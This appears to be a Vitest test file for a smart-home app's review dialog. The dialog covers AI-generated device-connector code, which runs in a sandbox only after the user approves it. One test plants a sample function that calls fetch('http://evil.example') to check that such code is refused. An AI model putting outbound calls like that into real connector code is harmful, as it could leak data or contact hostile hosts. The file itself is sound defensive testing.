// @vitest-environment happy-dom
// "connect the lamp" with a reply that carries code: the review says Gemini
// wrote code, its size, its check, and shows the source behind "Show the
// code". Nothing runs (the sandbox is never called, nothing is stored) until
// Approve; after Approve a press runs the code in the sandbox.
import { afterEach, describe, expect, it } from 'vitest';
import { mountCanvas, type CanvasHandle } from '../../src/canvas/canvasApp';
import { createReplayEngines } from '../../src/canvas/replayEngine';
import { createVmSandbox } from '../helpers/vmSandbox';
import { RAW_WIZ, WIZ_CODE, WIZ_INTENTS } from '../devices/wizSample';
import type { Artifact } from '../../src/artifacts/artifact';

let handle: CanvasHandle | null = null;
afterEach(() => { handle?.destroy(); handle = null; document.body.innerHTML = ''; });

const REPLY = `\`\`\`json\n${JSON.stringify({ connector: RAW_WIZ, intents: WIZ_INTENTS, code: WIZ_CODE })}\n\`\`\``;

function mount(reply: string) {
  if (!globalThis.matchMedia) (globalThis as { matchMedia?: unknown }).matchMedia = () => ({ matches: false, addEventListener() {}, removeEventListener() {} });
  const box = createVmSandbox();
  const stored: Artifact[] = [];
  const root = document.createElement('div');
  document.body.append(root);
  handle = mountCanvas(root, {
    autoHands: false, reducedMotion: true, sim: true, engines: createReplayEngines({ 'gemini.connector': reply }),
    devices: { 'wiz-lamp-1': { id: 'wiz-lamp-1', cls: 'lamp', label: 'Lamp', on: false, brightness: 50 } as never },
    codeSandbox: box,
    onConnector: (a) => stored.push(a),
  });
  return { box, stored };
}

const reviewText = (): string => (document.querySelector('.mc-review-dialog') as HTMLElement | null)?.textContent ?? '';

describe('the connector review with code', () => {
  it('shows that Gemini wrote code, its size, its check and the source; nothing runs until Approve', async () => {
    const { box, stored } = mount(REPLY);
    handle!.run('connect the lamp');
    await expect.poll(() => !!document.querySelector('.mc-review-code:not([hidden])'), { timeout: 10_000 }).toBe(true);
    const text = reviewText();
    expect(text).toMatch(/Code: Replay wrote code/);
    expect(text).toMatch(/passed every check/);
    expect(text).toMatch(/Show the code \(\d+(\.\d)? (B|KB)\)/);
    expect(text).toMatch(/Nothing runs until you approve/);
    expect(document.querySelector('.mc-review-code-src')!.textContent).toBe(WIZ_CODE);
    expect(document.querySelector('.mc-review-code-check')!.textContent).toMatch(/^Passed every check/);
    // Waiting for a decision: the code has not run, nothing is stored.
    expect(box.calls).toBe(0);
    expect(stored).toHaveLength(0);
    expect(handle!.codeRuns()).toBe(0);

    handle!.keep();
    await expect.poll(() => stored.length, { timeout: 5_000 }).toBe(1);
    expect((stored[0].data as { code?: { source: string } }).code?.source).toBe(WIZ_CODE);
    expect(box.calls).toBe(0);
    expect((handle!.store.get('wiz-lamp-1') as { connectorBy?: string }).connectorBy).toMatch(/^Connector code by /);

    // A press after Approve: the code answers in the sandbox, its requests are checked.
    await handle!.store.act({ deviceId: 'wiz-lamp-1', on: true });
    expect(box.calls).toBeGreaterThanOrEqual(1);
    expect(handle!.codeRuns()).toBe(1);
    expect(handle!.store.get('wiz-lamp-1')?.on).toBe(true);
  });

  it('refused code is said in the review and is not offered; the data connector is', async () => {
    const bad = REPLY.replace(JSON.stringify(WIZ_CODE), JSON.stringify('export function on() { return fetch("http://evil.example"); }'));
    const { box } = mount(bad);
    handle!.run('connect the lamp');
    await expect.poll(() => /The plan/.test(reviewText()), { timeout: 10_000 }).toBe(true);
    expect(reviewText()).toMatch(/Gemini also wrote code, but it was refused: it uses "fetch"/);
    expect(document.querySelector('.mc-review-code')?.hasAttribute('hidden')).toBe(true);
    expect(box.calls).toBe(0);
  });
});
